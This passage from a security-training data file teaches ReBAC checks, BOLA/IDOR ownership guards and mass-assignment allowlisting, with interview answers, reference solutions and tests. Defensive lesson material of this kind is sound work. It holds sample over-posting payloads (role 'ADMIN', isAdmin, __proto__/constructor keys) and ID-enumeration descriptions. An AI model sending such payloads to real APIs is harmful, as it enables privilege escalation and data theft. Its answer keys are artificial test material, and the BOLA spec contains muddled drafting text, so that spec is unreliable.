        title: "NexusTrade Multi-Workspace Deal Room OpenFGA / ReBAC Check",
        scenario: "When a trader attempts to view a private deal-room spreadsheet, NexusTrade queries its ReBAC authorization service to resolve nested team memberships and parent workspace permissions.",
        code: [
          "export async function canViewDealSheet(fgaClient, userId, sheetId) {",
          "  const { allowed } = await fgaClient.check({",
          "    user: `user:${userId}`,",
          "    relation: 'viewer',",
          "    object: `dealsheet:${sheetId}`",
          "  });",
          "  if (!allowed) {",
          "    throw new Error('REBAC_ACCESS_DENIED');",
          "  }",
          "  return true;",
          "}"
        ].join('\n'),
        walkthrough: "Instead of duplicating complex SQL joins across Node services, the application makes one clean <code>Check(user, relation, object)</code> call; the ReBAC graph walks direct shares, <code>owner -&gt; editor -&gt; viewer</code> rewrites, nested groups, and parent folder inheritance automatically."
      },
      interviewQuestions: [
        {
          targetFirms: "Google, Carta, AuthZed, Figma",
          question: "Design how Google Zanzibar answers Check(subject, relation, object) across nested folders, groups, and permission rewrites without N+1 database bottlenecks.",
          whatInterviewerExpects: "Tuple storage (object#relation@subject), recursive/BFS graph traversal over direct matches, relation rewrites (owner->editor->viewer), usersets (group#member), and parent tuple-to-userset arrows, bounded by visited tracking and zookie snapshot consistency.",
          trapToAvoid: "Forgetting cycle detection on nested user groups (Group A includes Group B includes Group A) or omitting relation inheritance.",
          modelAnswer: "<p>Zanzibar stores fine-grained authorization facts as <code>object#relation@subject</code> tuples. A <code>Check</code> request traverses a graph expanding three edges: (1) higher relations on the same object (<code>owner -&gt; editor -&gt; viewer</code>), (2) userset indirection (<code>group:eng#member</code>), and (3) parent tuple-to-userset links (<code>parent -&gt; viewer</code>). Tracking visited <code>(object, relation)</code> pairs prevents cycles in nested groups.</p>"
        },
        {
          targetFirms: "Google, Carta, AuthZed, Figma",
          question: "What is the \"New Enemy Problem\" in Google Zanzibar, and how do Zookies solve it?",
          whatInterviewerExpects: "Suppose Alice removes Bob from a secret folder and immediately uploads a new secret file into that folder. If a stale read replica answers <code>Check()</code> before replication catches up, Bob briefly sees the new file! Passing a causal timestamp token (<code>zookie</code>) saved at write time guarantees reads evaluate at least at that snapshot.",
          trapToAvoid: "Using eventually consistent read replicas for ReBAC checks without causal consistency tokens.",
          modelAnswer: "<p>In the <strong>New Enemy Problem</strong>, Bob is removed from a folder at <code>t=1</code> and a new secret is added at <code>t=2</code>, yet a stale cache/replica at <code>t=0</code> lets Bob read the <code>t=2</code> file. Zanzibar stamps writes with a causal consistency token (<strong>zookie</strong>) stored on the resource; <code>Check()</code> requires the graph snapshot to be at least as fresh as that zookie.</p>"
        },
        {
          targetFirms: "OpenFGA, Okta",
          question: "How do you combine ReBAC efficiently with SQL pagination when listing \"all 20 documents visible to Bob\" out of 1,000,000?",
          whatInterviewerExpects: "Never fetch 1M IDs and call <code>Check()</code> 1M times; use Zanzibar <code>ListObjects</code> (reverse graph expansion from Bob) or maintain a materialized/indexed local projection if scale demands.",
          trapToAvoid: "Looping <code>await fga.check(...)</code> inside an API list endpoint over thousands of rows.",
          modelAnswer: "<p>Calling <code>Check()</code> in a loop causes massive RPC amplification. Use the ReBAC engine's <strong>ListObjects</strong> reverse-expansion API (walking outward from <code>user:bob</code> to reachable objects) to obtain authorized IDs first, or push simplified ACL filters into the primary database query.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>checkRebacRelation(tuples, relationConfig, subject, relation, object)</code>.</p>
<ul>
  <li><code>tuples</code>: array of <code>{ object: string, relation: string, subject: string }</code>. (Group/userset subjects are encoded as <code>'group:eng#member'</code>).</li>
  <li><code>relationConfig</code>: <code>{ impliedBy?: { [rel]: string[] }, inheritParentRel?: string[] }</code> (e.g. <code>impliedBy: { viewer: ['editor'], editor: ['owner'] }</code> means checking <code>viewer</code> also succeeds if subject has <code>editor</code>; <code>inheritParentRel: ['viewer']</code> means if <code>(object, 'parent', parentObj)</code> exists, check <code>viewer</code> on <code>parentObj</code>).</li>
  <li>Run BFS starting at <code>{ obj: object, rel: relation, path: [object + '#' + relation] }</code> with a <code>visited</code> Set on <code>obj + '#' + rel</code>:
    <ul>
      <li>Check direct tuple match <code>t.object === obj &amp;&amp; t.relation === rel &amp;&amp; t.subject === subject</code> → return <code>{ allowed: true, hops: path.length - 1, viaPath: path }</code>.</li>
      <li>For any matching userset tuple where <code>t.subject</code> contains <code>'#'</code> (say <code>targetObj#targetRel</code>), check recursively/BFS if <code>subject</code> holds <code>targetRel</code> on <code>targetObj</code>!</li>
      <li>Expand implied higher relations from <code>relationConfig.impliedBy[rel]</code> on same <code>obj</code> first, then if <code>(relationConfig.inheritParentRel || []).includes(rel)</code>, enqueue every <code>parentObj</code> linked via <code>{ object: obj, relation: 'parent', subject: parentObj }</code> keeping relation <code>rel</code>.</li>
    </ul>
  </li>
  <li>If unreachable return <code>{ allowed: false, hops: -1, viaPath: [] }</code>.</li>
</ul>`,
      functionName: 'checkRebacRelation',
      starterCode: `/**
 * @param {Array<{ object: string, relation: string, subject: string }>} tuples
 * @param {Object} relationConfig
 * @param {string} subject
 * @param {string} relation
 * @param {string} object
 */
function checkRebacRelation(tuples, relationConfig, subject, relation, object) {
  // Implement Zanzibar ReBAC tuple graph traversal with cycle guard
}`,
      referenceSolution: `function checkRebacRelation(tuples, relationConfig, subject, relation, object) {
  const cfg = relationConfig || {};
  const impliedBy = cfg.impliedBy || {};
  const inheritParentRel = new Set(cfg.inheritParentRel || []);

  const search = (targetSub, targetRel, targetObj, outerVisited) => {
    const queue = [{ obj: targetObj, rel: targetRel, path: [targetObj + '#' + targetRel] }];
    const visited = new Set();

    while (queue.length > 0) {
      const { obj, rel, path } = queue.shift();
      const key = obj + '#' + rel;
      if (visited.has(key) || outerVisited.has(key)) continue;
      visited.add(key);

      for (const t of tuples || []) {
        if (t.object !== obj || t.relation !== rel) continue;
        if (t.subject === targetSub) {
          return { allowed: true, hops: path.length - 1, viaPath: path };
        }
        if (t.subject.includes('#')) {
          const [uObj, uRel] = t.subject.split('#');
          const nextOuter = new Set(outerVisited);
          nextOuter.add(key);
          const subRes = search(targetSub, uRel, uObj, nextOuter);
          if (subRes.allowed) {
            return {
              allowed: true,
              hops: path.length + subRes.hops,
              viaPath: path.concat(subRes.viaPath)
            };
          }
        }
      }

      for (const higherRel of impliedBy[rel] || []) {
        queue.push({ obj, rel: higherRel, path: path.concat(obj + '#' + higherRel) });
      }

      if (inheritParentRel.has(rel)) {
        for (const t of tuples || []) {
          if (t.object === obj && t.relation === 'parent') {
            queue.push({ obj: t.subject, rel, path: path.concat(t.subject + '#' + rel) });
          }
        }
      }
    }
    return { allowed: false, hops: -1, viaPath: [] };
  };

  return search(subject, relation, object, new Set());
}`,
      hints: [
        'Handle three edges inside BFS: same-object relation rewrites (<code>editor -&gt; viewer</code>), parent folder inheritance (<code>parent</code>), and userset group expansion (<code>group:eng#member</code>).',
        'Pass an immutable copy of <code>visited</code> into recursive userset checks to terminate nested group cycles safely.'
      ],
      tests: [
        {
          description: 'Resolves transitive doc viewer via parent folder + group member + owner rewrite',
          input: [
            [
              { object: 'doc:q4', relation: 'parent', subject: 'folder:finance' },
              { object: 'folder:finance', relation: 'owner', subject: 'group:controllers#member' },
              { object: 'group:controllers', relation: 'member', subject: 'user:varun' }
            ],
            { impliedBy: { viewer: ['editor'], editor: ['owner'] }, inheritParentRel: ['viewer', 'editor'] },
            'user:varun',
            'viewer',
            'doc:q4'
          ],
          expected: {
            allowed: true,
            hops: 4,
            viaPath: [
              'doc:q4#viewer',
              'doc:q4#editor',
              'folder:finance#editor',
              'folder:finance#owner',
              'group:controllers#member'
            ]
          }
        },
        {
          description: 'Terminates safely on cyclic group membership without match',
          input: [
            [
              { object: 'group:a', relation: 'member', subject: 'group:b#member' },
              { object: 'group:b', relation: 'member', subject: 'group:a#member' },
              { object: 'doc:1', relation: 'viewer', subject: 'group:a#member' }
            ],
            { impliedBy: { viewer: ['editor'] }, inheritParentRel: ['viewer'] },
            'user:bob',
            'viewer',
            'doc:1'
          ],
          expected: { allowed: false, hops: -1, viaPath: [] }
        },
        {
          description: 'Denies write/editor access when user only has direct viewer tuple',
          input: [
            [{ object: 'doc:1', relation: 'viewer', subject: 'user:alice' }],
            { impliedBy: { viewer: ['editor'], editor: ['owner'] }, inheritParentRel: ['viewer'] },
            'user:alice',
            'editor',
            'doc:1'
          ],
          expected: { allowed: false, hops: -1, viaPath: [] }
        }
      ]
    },
    {
      id: 'sec-30',
      title: 'BOLA / IDOR Ownership & Resource-Scope Guard (OWASP API1)',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Broken Object Level Authorization (OWASP API Security Top 10 #1)</h4>
<p><strong>BOLA / IDOR (Insecure Direct Object Reference)</strong> is the #1 most common high-severity API vulnerability in production systems. Authentication only proves <em>who you are</em> (<code>jwt.sub = "user-101"</code>)—NOT whether you own <code>GET /api/orders/ORD-9992</code>! Guessing or incrementing sequential order IDs leaks another user's or another tenant's records whenever controllers trust URL params without server-side ownership checks.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Microflow & Entity XPath Owner = [%CurrentUser%] Rule',
        explanation: 'Even after passing Mendix Role-Based Access on a REST endpoint, every Retrieve action by ID MUST verify Owner/Tenant ownership via XPath [System.owner = [%CurrentUser%]] or explicit delegation association.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Uber, Airbnb, HackerOne',
        question: 'Why does having valid authentication + RBAC TRADER role NOT protect against BOLA/IDOR, and why do random UUIDs alone fail to fix it?',
        whatInterviewerExpects: 'RBAC only checks role vs action type, not object ownership; UUIDs only obscure IDs (logs/Referrer/history still leak them). Real fix: enforce server-side tenantId + ownerId/ACL checks derived strictly from verified JWT sub on every object access.',
        trapToAvoid: 'Claiming switching sequential integers to UUIDv4 solves IDOR.',
        modelAnswer: '<p>RBAC answers whether a user can call <code>GET /orders/:id</code> at all, not <em>which</em> order IDs belong to them. Switching to UUIDs merely delays enumeration because UUIDs leak in URLs, logs, and analytics. Stopping <strong>OWASP API1 BOLA</strong> mandates deriving <code>sub</code> and <code>tenantId</code> from the verified token and asserting object ownership or explicit ACL grant on every query.</p>'
      },
      beginnerGuide: [
        "<h4>Why BOLA / IDOR (OWASP API1) Exists</h4>",
        "<p>Imagine checking into a hotel: the front desk verifies your passport and hands you a valid keycard for Room 204. Now you walk down the hall and tap your keycard on Room 205—if the door opens, that's <strong>BOLA (Broken Object Level Authorization)</strong>, also known as <strong>IDOR</strong>! In APIs, logging in and having the <code>TRADER</code> role proves you can call <code>GET /api/orders/:id</code>, NOT that order <code>ORD-999</code> belongs to you!</p>",
        "<h4>Real-World Breaches from BOLA</h4>",
        "<p>BOLA is #1 on the OWASP API Security Top 10 because it is devastatingly simple to exploit: an attacker simply changes <code>/api/orders/1001</code> to <code>/api/orders/1002</code> in browser DevTools or Postman and downloads every customer's trades, invoices, or medical records! Even switching sequential numbers to random UUIDs fails if those UUIDs ever appear in URLs, emails, or logs.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Never trust caller-supplied user IDs:</strong> Always derive <code>actor.sub</code> and <code>actor.tenantId</code> solely from the verified JWT/session.</li>",
        "  <li><strong>Enforce tenant boundary FIRST:</strong> Reject immediately if <code>actor.tenantId !== resource.tenantId</code>.</li>",
        "  <li><strong>Check ownership or explicit ACL grant:</strong> Allow only if <code>resource.ownerId === actor.sub</code>, or an explicit shared ACL grants that specific <code>action</code>, or a verified admin scope applies within the same tenant.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix developers often rely solely on Microflow Access (allowing the <code>Trader</code> Module Role to call a REST GET microflow) and forget XPath ownership constraints. Always enforce <code>[System.owner = $CurrentUser]</code> on Entity Access AND verify tenant/ownership inside every retrieve-by-ID microflow.",
        inFullStack: "Full-stack Node/Express/Prisma handlers embed <code>WHERE id = $1 AND tenant_id = $2 AND owner_id = $3</code> directly in SQL/ORM queries—returning 404/403 identically so attackers cannot even probe whether foreign IDs exist.",
        mentalBridge: "Authentication proves who you are; RBAC proves what buttons you can click; Object-Level Authorization (BOLA defense) proves THIS specific record is actually yours."
      },
      realtimeExample: {
        title: "NexusTrade Order Detail Ownership & Tenant SQL Guard",
        scenario: "When a trader fetches <code>GET /api/v1/orders/:orderId</code>, NexusTrade scopes the PostgreSQL query directly by the verified JWT <code>tenantId</code> and <code>sub</code> (or explicit desk-manager delegation) so cross-user ID guessing fails closed.",
        code: [
          "export async function getAuthorizedOrder(db, authClaims, orderId) {",
          "  const row = await db.oneOrNone(",
          "    `SELECT id, tenant_id, owner_id, symbol, qty, status",
          "       FROM orders",
          "      WHERE id = $1",
          "        AND tenant_id = $2",
          "        AND (owner_id = $3 OR $4 = ANY(shared_viewer_ids))`,",
          "    [orderId, authClaims.tenantId, authClaims.sub, authClaims.sub]",
          "  );",
          "  // Return uniform 404 whether missing or unauthorized to prevent ID existence probing",
          "  if (!row) return null;",
          "  return row;",
          "}"
        ].join('\n'),
        walkthrough: "Pushing <code>tenant_id = $2</code> and ownership into the SQL <code>WHERE</code> clause makes BOLA impossible even under code refactors, and returning <code>null</code> (HTTP 404) prevents attackers from enumerating valid foreign order IDs via 403 vs 404 oracle differences."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Uber, Airbnb, HackerOne",
          question: "Why does having valid authentication + RBAC TRADER role NOT protect against BOLA/IDOR, and why do random UUIDs alone fail to fix it?",
          whatInterviewerExpects: "RBAC only checks role vs action type, not object ownership; UUIDs only obscure IDs (logs/Referrer/history still leak them). Real fix: enforce server-side tenantId + ownerId/ACL checks derived strictly from verified JWT sub on every object access.",
          trapToAvoid: "Claiming switching sequential integers to UUIDv4 solves IDOR.",
          modelAnswer: "<p>RBAC answers whether a user can call <code>GET /orders/:id</code> at all, not <em>which</em> order IDs belong to them. Switching to UUIDs merely delays enumeration because UUIDs leak in URLs, logs, and analytics. Stopping <strong>OWASP API1 BOLA</strong> mandates deriving <code>sub</code> and <code>tenantId</code> from the verified token and asserting object ownership or explicit ACL grant on every query.</p>"
        },
        {
          targetFirms: "Stripe, Uber, Airbnb, HackerOne",
          question: "Should a BOLA check failure return <code>403 Forbidden</code> or <code>404 Not Found</code>?",
          whatInterviewerExpects: "For private user-owned resources queried by ID (like <code>/orders/:id</code>), returning <code>404 Not Found</code> prevents ID existence enumeration (distinguishing \"does not exist\" from \"exists and belongs to someone else\"); <code>403</code> is fine when resource existence is public or user lacks the general capability.",
          trapToAvoid: "Returning 403 for existing foreign IDs and 404 for nonexistent IDs when IDs are sensitive.",
          modelAnswer: "<p>Returning <code>403</code> for another tenant's order and <code>404</code> for nonexistent IDs creates an existence oracle letting attackers enumerate active IDs. Scoping the query with <code>WHERE id = $1 AND owner_id = $2</code> and returning a uniform <code>404 Not Found</code> closes both access and enumeration.</p>"
        },
        {
          targetFirms: "Coinbase, Shopify",
          question: "Why do BOLA vulnerabilities frequently creep into GraphQL and batch endpoints (<code>POST /orders/batch</code>)?",
          whatInterviewerExpects: "Engineers remember to guard single-resource REST routes yet forget nested GraphQL resolvers (<code>user.orders</code>, <code>node(id: \"...\")</code>) or array-ID batch endpoints where one unauthorized ID hides among 10 valid IDs.",
          trapToAvoid: "Checking ownership only on the first item of a batch array or trusting GraphQL parent context blindly.",
          modelAnswer: "<p>Developers frequently guard <code>GET /orders/:id</code> yet forget GraphQL <code>node(id)</code> lookups or batch endpoints like <code>POST /orders/export</code> accepting <code>ids: [...]</code>. Enforce authorization inside the central repository/service layer on every single ID regardless of entry transport.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>authorizeResourceAccess(actor, resource, action)</code> where <code>action</code> is <code>'read' | 'write' | 'delete'</code>.</p>
<ul>
  <li><code>actor</code>: <code>{ sub: string, tenantId: string, roles: string[] }</code></li>
  <li><code>resource</code>: <code>{ tenantId: string, ownerId: string, sharedWith?: { [userId: string]: ('read'|'write')[] } }</code></li>
  <li>Enforce strict tenant isolation first: if <code>actor.tenantId !== resource.tenantId</code> → deny with <code>{ allowed: false, reason: 'CROSS_TENANT_BOLA_BLOCKED' }</code>.</li>
  <li>If <code>resource.ownerId === actor.sub</code> → allow with <code>{ allowed: true, reason: 'RESOURCE_OWNER' }</code>.</li>
  <li>If <code>actor.roles.includes('TENANT_ADMIN')</code> and <code>action !== 'delete'</code> (or even delete if admin? Specify: <code>TENANT_ADMIN</code> allowed for <code>read</code> and <code>write</code>, while owner-only or explicit ACL governs delegates; wait—let's allow <code>TENANT_ADMIN</code> for all actions within same tenant except let's keep it clean: check explicit ACL <code>resource.sharedWith[actor.sub]</code> includes <code>action</code> → <code>'SHARED_ACL_GRANT'</code>, OR <code>actor.roles.includes('TENANT_ADMIN')</code> → <code>'TENANT_ADMIN_OVERRIDE'</code>!).</li>
  <li>Otherwise deny with <code>{ allowed: false, reason: 'IDOR_OWNERSHIP_DENIED' }</code>.</li>
</ul>`,
      functionName: 'authorizeResourceAccess',
      starterCode: `/**
 * @param {{ sub: string, tenantId: string, roles: string[] }} actor
 * @param {Object} resource
 * @param {'read'|'write'|'delete'} action
 */
function authorizeResourceAccess(actor, resource, action) {
  // Implement OWASP API1 BOLA / IDOR ownership guard
}`,
      referenceSolution: `function authorizeResourceAccess(actor, resource, action) {
  if (!actor || !resource || actor.tenantId !== resource.tenantId) {
    return { allowed: false, reason: 'CROSS_TENANT_BOLA_BLOCKED' };
  }
  if (resource.ownerId === actor.sub) {
    return { allowed: true, reason: 'RESOURCE_OWNER' };
  }
  const acl = resource.sharedWith && Object.prototype.hasOwnProperty.call(resource.sharedWith, actor.sub)
    ? resource.sharedWith[actor.sub]
    : null;
  if (Array.isArray(acl) && acl.includes(action)) {
    return { allowed: true, reason: 'SHARED_ACL_GRANT' };
  }
  if (Array.isArray(actor.roles) && actor.roles.includes('TENANT_ADMIN')) {
    return { allowed: true, reason: 'TENANT_ADMIN_OVERRIDE' };
  }
  return { allowed: false, reason: 'IDOR_OWNERSHIP_DENIED' };
}`,
      hints: [
        'Reject cross-tenant requests FIRST, even for admins, unless explicitly scoped.',
        'Check owner equality first, then per-user <code>sharedWith</code> ACL via <code>hasOwnProperty</code>, then same-tenant admin role.'
      ],
      tests: [
        {
          description: 'Blocks TENANT_ADMIN from reading foreign tenant object (Cross-Tenant BOLA)',
          input: [
            { sub: 'admin-a', tenantId: 'tenant-a', roles: ['TENANT_ADMIN'] },
            { tenantId: 'tenant-b', ownerId: 'user-b', sharedWith: {} },
            'read'
          ],
          expected: { allowed: false, reason: 'CROSS_TENANT_BOLA_BLOCKED' }
        },
        {
          description: 'Denies horizontal IDOR attempt by peer TRADER within same tenant',
          input: [
            { sub: 'trader-2', tenantId: 'tenant-a', roles: ['TRADER'] },
            { tenantId: 'tenant-a', ownerId: 'trader-1', sharedWith: { 'trader-2': ['read'] } },
            'delete'
          ],
          expected: { allowed: false, reason: 'IDOR_OWNERSHIP_DENIED' }
        },
        {
          description: 'Approves delegated read grant in sharedWith ACL',
          input: [
            { sub: 'trader-2', tenantId: 'tenant-a', roles: ['TRADER'] },
            { tenantId: 'tenant-a', ownerId: 'trader-1', sharedWith: { 'trader-2': ['read'] } },
            'read'
          ],
          expected: { allowed: true, reason: 'SHARED_ACL_GRANT' }
        }
      ]
    },
    {
      id: 'sec-31',
      title: 'Mass Assignment & Over-Posting Allowlist Guard (OWASP API3)',
      tier: 'Tier 4: Enterprise Authorization — RBAC, ABAC & Multi-Tenancy',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Stopping Property-Level Over-Posting (<code>{"isAdmin": true, "balance": 999999}</code>)</h4>
<p>Calling <code>Object.assign(userRecord, req.body)</code> or Prisma/ORM <code>update({ data: req.body })</code> lets an attacker pass extra JSON fields during profile updates (<code>role: "ADMIN"</code>, <code>tier: "UNLIMITED"</code>, <code>tenantId: "other"</code>, or prototype keys <code>__proto__</code>). OWASP API3 (Broken Object Property Level Authorization) demands strict <strong>role-scoped field allowlisting</strong> rather than blocklists!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Attribute-Level Write Permissions + Dedicated Input Non-Persistent DTOs',
        explanation: 'Never bind an Import Mapping directly onto a persisted Account entity; deserialize JSON into a dedicated DTO Non-Persistent Entity and explicitly copy ONLY allowed fields in a Change Object activity.'
      },
      interviewQuestion: {
        targetFirms: 'Shopify, GitHub, Stripe, Airbnb',
        question: 'Explain why blocklisting fields like role or isAdmin fails against Mass Assignment, and how GitHub famously got bitten by it.',
        whatInterviewerExpects: 'Blocklists drift whenever new privileged columns are added to the DB model; GitHub once suffered public SSH key mass-assignment allowing a user to overwrite organization_id. Always map validated DTO fields via explicit role-keyed allowlists.',
        trapToAvoid: 'Writing delete req.body.role; Object.assign(user, req.body) (fails on newly added columns and prototype keys!).',
        modelAnswer: '<p>Blocklists break silently the moment an engineer adds a new column like <code>kycApproved</code> or <code>feeDiscount</code> to the schema. Safe APIs invert the model: iterate strictly over a role-specific <strong>allowlist</strong> (DTO schema), drop unknown properties and prototype-pollution keys (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), and return stripped field telemetry for security monitoring.</p>'
      },
      beginnerGuide: [
        "<h4>Why Mass Assignment / Over-Posting (OWASP API3) Exists</h4>",
        "<p>Suppose your frontend profile form only displays inputs for <code>displayName</code> and <code>timezone</code>. A developer writes <code>Object.assign(user, req.body)</code> or <code>prisma.user.update({ data: req.body })</code> to save time. An attacker intercepts that PATCH request in Burp Suite and adds <code>\"role\": \"ADMIN\", \"kycVerified\": true</code>—and the database happily updates those hidden columns too!</p>",
        "<h4>Real-World Breaches from Mass Assignment</h4>",
        "<p>GitHub famously suffered a critical Mass Assignment vulnerability in 2012 when an attacker added <code>organization_id</code> to a public SSH key update payload and gained commit access to Rails! Even blocklisting <code>delete req.body.role</code> fails the very next week when another developer adds a new column like <code>feeDiscountTier</code>.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Invert from blocklist to explicit allowlist:</strong> Define exactly which fields each actor role is allowed to modify (e.g., <code>USER</code>: <code>[\"displayName\", \"timezone\"]</code>).</li>",
        "  <li><strong>Iterate ONLY over the allowlist keys:</strong> Check <code>Object.hasOwn(payload, field)</code> rather than looping over untrusted input keys.</li>",
        "  <li><strong>Ignore prototype-pollution &amp; unknown fields:</strong> Never touch <code>__proto__</code>, <code>constructor</code>, or <code>prototype</code>; optionally log stripped privileged attempts as security alerts.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Never attach a Published REST Import Mapping directly onto a persisted <code>Account</code> or <code>Order</code> entity! Always deserialize JSON into a dedicated Non-Persistent Input DTO entity, then copy ONLY allowlisted attributes inside a Change Object activity.",
        inFullStack: "Full-stack APIs validate incoming bodies with strict Zod/Valibot schemas (<code>z.object({ displayName: z.string() }).strict()</code> or explicit role-keyed allowlists) so unpermitted columns never reach ORM <code>update()</code> calls.",
        mentalBridge: "Treat <code>req.body</code> like an untrusted supermarket basket: only ring up the exact items on your approved allowlist—never sweep the whole basket onto your database model."
      },
      realtimeExample: {
        title: "NexusTrade Strict Zod + Role Allowlist Profile Patch Handler",
        scenario: "When a trader updates account preferences via <code>PATCH /api/v1/profile</code>, NexusTrade strips unpermitted fields using a role-scoped allowlist and emits a security metric if an attacker probes privileged columns like <code>isAdmin</code>.",
        code: [
          "const ROLE_PATCH_ALLOWLIST = {",
          "  TRADER: ['displayName', 'timezone', 'defaultSlippageBps'],",
          "  COMPLIANCE_ADMIN: ['displayName', 'timezone', 'kycStatus']",
          "};",
          "",
          "export function buildSafeProfilePatch(rawBody, actorRole, auditLogger) {",
          "  const allowed = ROLE_PATCH_ALLOWLIST[actorRole] || [];",
          "  const safePatch = {};",
          "  for (const key of allowed) {",
          "    if (Object.hasOwn(rawBody, key)) safePatch[key] = rawBody[key];",
          "  }",
          "  const rejected = Object.keys(rawBody).filter((k) => !allowed.includes(k));",
          "  if (rejected.includes('role') || rejected.includes('isAdmin') || rejected.includes('balance')) {",
          "    auditLogger.warn({ event: 'MASS_ASSIGNMENT_PROBE', rejected });",
          "  }",
          "  return safePatch;",
          "}"
        ].join('\n'),
        walkthrough: "Iterating over <code>allowed</code> instead of <code>Object.keys(rawBody)</code> makes it structurally impossible for new database columns or <code>__proto__</code> keys to slip into <code>safePatch</code>, while logging attempts against sensitive fields catches automated exploit scanners."
      },
      interviewQuestions: [
        {
          targetFirms: "Shopify, GitHub, Stripe, Airbnb",
          question: "Explain why blocklisting fields like role or isAdmin fails against Mass Assignment, and how GitHub famously got bitten by it.",
          whatInterviewerExpects: "Blocklists drift whenever new privileged columns are added to the DB model; GitHub once suffered public SSH key mass-assignment allowing a user to overwrite organization_id. Always map validated DTO fields via explicit role-keyed allowlists.",
          trapToAvoid: "Writing delete req.body.role; Object.assign(user, req.body) (fails on newly added columns and prototype keys!).",
          modelAnswer: "<p>Blocklists break silently the moment an engineer adds a new column like <code>kycApproved</code> or <code>feeDiscount</code> to the schema. Safe APIs invert the model: iterate strictly over a role-specific <strong>allowlist</strong> (DTO schema), drop unknown properties and prototype-pollution keys (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>), and return stripped field telemetry for security monitoring.</p>"
        },
        {
          targetFirms: "Shopify, GitHub, Stripe",
          question: "In a multi-step signup/KYC flow, how can Mass Assignment occur even if you use TypeScript interfaces like <code>req.body as UpdateProfileDto</code>?",
          whatInterviewerExpects: "TypeScript types are completely erased at runtime! Casting <code>req.body as DTO</code> performs ZERO runtime property stripping unless a runtime validator (Zod/AJV) or explicit allowlist loop filters keys.",
          trapToAvoid: "Assuming TypeScript compile-time interfaces filter extra runtime JSON keys sent over HTTP.",
          modelAnswer: "<p>TypeScript interfaces vanish completely when compiled to JavaScript—an attacker can still send <code>{\"displayName\":\"Bob\",\"isAdmin\":true}</code> at runtime and Prisma/Mongoose will persist <code>isAdmin</code>! Always enforce runtime schema stripping (e.g. Zod default stripping or explicit allowlist mapping).</p>"
        },
        {
          targetFirms: "Airbnb, Vercel",
          question: "What is the read-side twin of Mass Assignment (OWASP API3 Excessive Data Exposure), and how do you stop both?",
          whatInterviewerExpects: "Returning raw ORM entities (<code>res.json(userRow)</code>) leaks <code>passwordHash</code>, <code>mfaSecret</code>, or internal risk flags. Use explicit output DTO projections / SQL column lists alongside input allowlists.",
          trapToAvoid: "Returning <code>SELECT *</code> records straight to React JSON responses.",
          modelAnswer: "<p><strong>Excessive Data Exposure</strong> happens when APIs run <code>SELECT *</code> and serialize the full ORM entity to JSON, leaking internal fields like <code>mfaSecret</code> or <code>fraudScore</code>. Pair explicit input DTO allowlists on writes with explicit output DTO serializers (and explicit SQL <code>SELECT</code> columns) on reads.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>filterAllowedPatchFields(payload, actorRole, schemaPolicy)</code>.</p>
<ul>
  <li><code>schemaPolicy</code>: dictionary <code>{ [role]: string[] }</code> mapping each role to writable field names.</li>
  <li>Without mutating <code>payload</code>, build a clean null-prototype-safe plain object containing ONLY own enumerable keys of <code>payload</code> present in <code>schemaPolicy[actorRole]</code> AND NOT in <code>['__proto__', 'constructor', 'prototype']</code>.</li>
  <li>Collect any rejected or forbidden keys in sorted <code>blockedFields</code>.</li>
  <li>Return <code>{ sanitizedPatch, blockedFields, hasBlockedFields: blockedFields.length &gt; 0 }</code>.</li>
</ul>`,
      functionName: 'filterAllowedPatchFields',
      starterCode: `/**
 * @param {Object} payload
 * @param {string} actorRole
 * @param {Object<string, string[]>} schemaPolicy
 */
function filterAllowedPatchFields(payload, actorRole, schemaPolicy) {
  // Implement strict role-scoped allowlist DTO filter
}`,
      referenceSolution: `function filterAllowedPatchFields(payload, actorRole, schemaPolicy) {
  const allowedList = schemaPolicy && Object.prototype.hasOwnProperty.call(schemaPolicy, actorRole)
    ? schemaPolicy[actorRole]
    : [];
  const allowedSet = new Set(allowedList);
  const protoTrap = new Set(['__proto__', 'constructor', 'prototype']);

  const sanitizedPatch = {};
  const blockedFields = [];

  for (const key of Object.keys(payload || {})) {
    if (!protoTrap.has(key) && allowedSet.has(key)) {
      sanitizedPatch[key] = payload[key];
    } else {
      blockedFields.push(key);
    }
  }
  blockedFields.sort();

  return {
    sanitizedPatch,
    blockedFields,
    hasBlockedFields: blockedFields.length > 0
  };
}`,
      hints: [
        'Use <code>Object.keys(payload)</code> and always exclude <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code>.',
        'Unknown roles should resolve to an empty allowlist (fail closed!).'
      ],
      tests: [
        {
          description: 'Strips privilege escalation keys while preserving safe TRADER profile fields',
          input: [
            { displayName: 'Varun S', theme: 'dark', role: 'ADMIN', isVerified: true, constructor: 'evil' },
            'TRADER',
            { TRADER: ['displayName', 'theme'], ADMIN: ['displayName', 'theme', 'isVerified'] }
          ],
          expected: {
            sanitizedPatch: { displayName: 'Varun S', theme: 'dark' },
            blockedFields: ['constructor', 'isVerified', 'role'],
            hasBlockedFields: true
          }
        },
        {
          description: 'Fails closed for unknown role by stripping all properties',
          input: [
            { displayName: 'Attacker', tier: 'PRO' },
            'GUEST_UNKNOWN',
            { TRADER: ['displayName'] }
          ],
          expected: {
            sanitizedPatch: {},
            blockedFields: ['displayName', 'tier'],
            hasBlockedFields: true
          }
        },
        {
          description: 'Passes clean ADMIN patch with zero blocked fields',
          input: [
            { isVerified: true, displayName: 'Org Lead' },
            'ADMIN',
            { ADMIN: ['displayName', 'isVerified'] }
          ],
          expected: {
            sanitizedPatch: { isVerified: true, displayName: 'Org Lead' },
            blockedFields: [],
            hasBlockedFields: false
          }
        }
      ]
    },
    {
      id: 'sec-32',
